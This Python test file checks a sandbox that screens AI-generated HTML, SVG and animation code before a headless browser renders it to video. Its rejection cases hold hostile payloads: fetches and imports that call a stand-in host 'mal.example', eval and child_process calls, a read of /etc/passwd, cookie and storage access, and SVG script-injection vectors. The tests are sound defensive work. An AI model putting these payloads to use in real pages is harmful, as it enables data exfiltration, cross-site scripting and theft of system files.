"""Item 34: HyperFrames Custom Mode -- as seis linguagens em sandbox.

Duas camadas de prova, porque so uma delas depende da maquina:

1. **O sandbox** (puro, sempre roda). E o que este item tem de importante:
   o Copiloto escreve HTML/SVG/GSAP, e a fronteira e quem garante que
   `fetch`, `eval` e `<script src>` nao saem da caixa.
2. **O render** (precisa de Chrome/Edge headless). Onde ha navegador, o
   teste desenha de verdade e AMOSTRA O PIXEL -- um PNG vazio passaria por
   qualquer teste que so olhasse o tamanho do arquivo.

Sem navegador na maquina, a camada 2 e pulada com motivo (nao e verde falso:
o teste diz que nao provou).
"""

from __future__ import annotations

import json
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))
if str(REPO_ROOT / "backend") not in sys.path:
    sys.path.insert(0, str(REPO_ROOT / "backend"))

from engines.hyperframes.sandbox import (  # noqa: E402
    MAX_SOURCE_BYTES,
    WEB_KINDS,
    find_browser,
    render_web_source,
    validate_web_source,
)

FFMPEG = shutil.which("ffmpeg") or "ffmpeg"
NAVEGADOR = find_browser()

precise_browser = pytest.mark.skipif(
    NAVEGADOR is None, reason="sem Chrome/Edge headless para desenhar"
)

FONTES_OK = {
    "html": "<div style='padding:40px'><h1>Ola</h1></div>",
    "css": "body{background:#0b0f19}",
    "svg": ("<svg xmlns='http://www.w3.org/2000/svg' width='320' height='180'>"
            "<rect width='320' height='180' fill='#14324A'/></svg>"),
    "canvas": "document.getElementById('c').getContext('2d');",
    "gsap": "<div id='b'></div><script>gsap.to(document.getElementById('b'),{});</script>",
    "three": "<script>const s=new THREE.Scene();</script>",
}


# ----------------------------------------------------------------------
# 1. sandbox (puro)
# ----------------------------------------------------------------------
def test_as_seis_linguagens_sao_aceitas():
    assert WEB_KINDS == ("html", "css", "svg", "canvas", "gsap", "three")
    for kind in WEB_KINDS:
        assert validate_web_source(kind, FONTES_OK[kind])["kind"] == kind


def test_kind_fora_da_lista_e_recusado():
    with pytest.raises(ValueError, match="kind deve ser"):
        validate_web_source("php", "<?php echo 1; ?>")


@pytest.mark.parametrize("fonte", [
    "<script>fetch('http://mal.example/x')</script>",
    "<script>new XMLHttpRequest()</script>",
    "<script src='http://cdn.example/gsap.js'></script>",
    "<style>@import url(http://fonts.example/x.css)</style>",
    "<img src='http://mal.example/pixel.gif'>",
    "<script>import('http://mal.example/m.js')</script>",
])
def test_rede_e_barrada(fonte):
    with pytest.raises(ValueError, match="[Rr]ede|proibid"):
        validate_web_source("html", fonte)


@pytest.mark.parametrize("fonte", [
    "<script>eval('1+1')</script>",
    "<script>new Function('return 1')</script>",
    "<script>require('child_process')</script>",
    "<script>process.exit(1)</script>",
    "<script>fs.readFile('/etc/passwd')</script>",
])
def test_execucao_e_sistema_sao_barrados(fonte):
    with pytest.raises(ValueError, match="proibid"):
        validate_web_source("html", fonte)


@pytest.mark.parametrize("fonte", [
    "<script>localStorage.setItem('a','b')</script>",
    "<script>document.cookie</script>",
    "<script>indexedDB.open('x')</script>",
])
def test_dados_do_navegador_sao_barrados(fonte):
    with pytest.raises(ValueError, match="proibid"):
        validate_web_source("html", fonte)


@pytest.mark.parametrize("fonte", [
    "<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>",
    "<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'></svg>",
    "<svg xmlns='http://www.w3.org/2000/svg'><foreignObject></foreignObject></svg>",
    "<svg xmlns='http://www.w3.org/2000/svg'><a href='javascript:alert(1)'>x</a></svg>",
])
def test_svg_estruturalmente_limpo(fonte):
    """Em SVG a checagem e de ARVORE: `<script>` e `on*=` nao entram."""
    with pytest.raises(ValueError):
        validate_web_source("svg", fonte)


def test_handler_de_evento_e_barrado_fora_do_html():
    with pytest.raises(ValueError, match="on\\*"):
        validate_web_source("canvas", "<canvas onclick='x'></canvas>")


def test_fonte_vazia_e_recusada():
    with pytest.raises(ValueError, match="vazia"):
        validate_web_source("html", "   ")


def test_teto_de_tamanho():
    with pytest.raises(ValueError, match="bytes"):
        validate_web_source("html", "x" * (MAX_SOURCE_BYTES + 1))


def test_sem_raiz_esperada_e_recusado():
    with pytest.raises(ValueError, match="raiz"):
        validate_web_source("svg", "<div>nao e svg</div>")


def test_devolve_resumo_com_hash():
    info = validate_web_source("html", FONTES_OK["html"])
    assert info["bytes"] > 0
    assert len(info["sha256"]) == 64
    # O hash e a identidade da composicao: mesma fonte, mesmo hash.
    again = validate_web_source("html", FONTES_OK["html"])
    assert again["sha256"] == info["sha256"]


def test_validacao_nunca_executa_a_fonte():
    """Se executasse, este teste teria criado um arquivo no disco."""
    marcador = Path(sys.prefix) / "pvs_nao_deve_existir.txt"
    fonte = (
        "<script>require('fs').writeFileSync("
        + repr(str(marcador)).replace("'", '"')
        + ",'vazou')</script>"
    )
    with pytest.raises(ValueError):
        validate_web_source("html", fonte)
    assert not marcador.exists()


# ----------------------------------------------------------------------
# 2. render (precisa de navegador)
# ----------------------------------------------------------------------
@precise_browser
@pytest.mark.parametrize("kind", list(WEB_KINDS))
def test_renderiza_cada_linguagem(kind, tmp_path):
    alvo = tmp_path / f"{kind}.mp4"
    # Um quadro por linguagem: CADA chamada e um Chrome novo (~10 s), e aqui
    # o que se prova e que o filho monta, nao a animacao.
    render_web_source(FFMPEG, kind, FONTES_OK[kind], alvo,
                      width=320, height=180, duration=1.0, fps=24, frames=1)
    assert alvo.is_file() and alvo.stat().st_size > 500
    p = subprocess.run(
        [shutil.which("ffprobe") or "ffprobe", "-v", "error",
         "-select_streams", "v:0", "-show_entries", "stream=width,height",
         "-of", "csv=p=0", str(alvo)],
        capture_output=True, text=True, check=True,
    )
    assert p.stdout.strip() == "320,180"


@precise_browser
def test_svg_desenha_o_que_eu_pedi(tmp_path):
    """AMOSTRA O PIXEL: um PNG vazio tambem teria mais de 500 bytes.

    Fundo #14324A com circulo #FFDD55 no centro -- os dois tem de aparecer
    no video, senao o navegador nao desenhou nada e o item e enfeite.
    """
    svg = (
        "<svg xmlns='http://www.w3.org/2000/svg' width='320' height='180'>"
        "<rect width='320' height='180' fill='#14324A'/>"
        "<circle cx='160' cy='90' r='50' fill='#FFDD55'/></svg>"
    )
    alvo = tmp_path / "circulo.mp4"
    render_web_source(FFMPEG, "svg", svg, alvo,
                      width=320, height=180, duration=1.0, fps=24, frames=1)
    quadro = tmp_path / "q.png"
    subprocess.run([FFMPEG, "-y", "-v", "error", "-i", str(alvo),
                    "-frames:v", "1", str(quadro)], check=True)

    def pixel(x: int, y: int) -> tuple:
        p = subprocess.run(
            [FFMPEG, "-v", "error", "-i", str(quadro), "-vf", f"crop=1:1:{x}:{y}",
             "-frames:v", "1", "-f", "rawvideo", "-pix_fmt", "rgb24", "-"],
            capture_output=True, check=True,
        )
        return tuple(p.stdout[:3])

    centro = pixel(160, 90)
    canto = pixel(10, 10)
    # Amarelo quente no meio (R e G altos, B baixo)...
    assert centro[0] > 180 and centro[1] > 150 and centro[2] < 140, centro
    # ...e azul frio no canto (B maior que R).
    assert canto[2] > canto[0], canto


@precise_browser
def test_capturas_preservam_duracao_e_fps_declarados(tmp_path):
    """A quantidade de capturas não pode encurtar a duração solicitada."""
    fonte = FONTES_OK["html"]
    um = tmp_path / "um.mp4"
    varios = tmp_path / "varios.mp4"
    render_web_source(FFMPEG, "html", fonte, um, width=320, height=180,
                      duration=2.0, fps=24, frames=1)
    render_web_source(FFMPEG, "html", fonte, varios, width=320, height=180,
                      duration=2.0, fps=24, frames=3)

    def duracao_e_quadros(path: Path) -> tuple[float, int]:
        p = subprocess.run(
            [shutil.which("ffprobe") or "ffprobe", "-v", "error",
             "-count_frames", "-show_entries", "stream=duration,nb_read_frames",
             "-of", "json", str(path)],
            capture_output=True, text=True, check=True, timeout=30,
        )
        stream = json.loads(p.stdout)["streams"][0]
        return float(stream["duration"]), int(stream["nb_read_frames"])

    for path in (um, varios):
        duration, frames = duracao_e_quadros(path)
        assert abs(duration - 2.0) < 1 / 24
        assert frames == 48


def test_sem_navegador_o_erro_explica_o_que_falta(tmp_path, monkeypatch):
    """Nao empacotamos navegador: a mensagem tem de dizer isso."""
    monkeypatch.setattr("engines.hyperframes.sandbox.find_browser", lambda: None)
    with pytest.raises(RuntimeError, match="navegador"):
        render_web_source(FFMPEG, "html", FONTES_OK["html"], tmp_path / "x.mp4")


def test_resolucao_fora_de_faixa_e_recusada(tmp_path):
    with pytest.raises(ValueError, match="Resolucao"):
        render_web_source(FFMPEG, "html", FONTES_OK["html"], tmp_path / "x.mp4",
                          width=10, height=10)
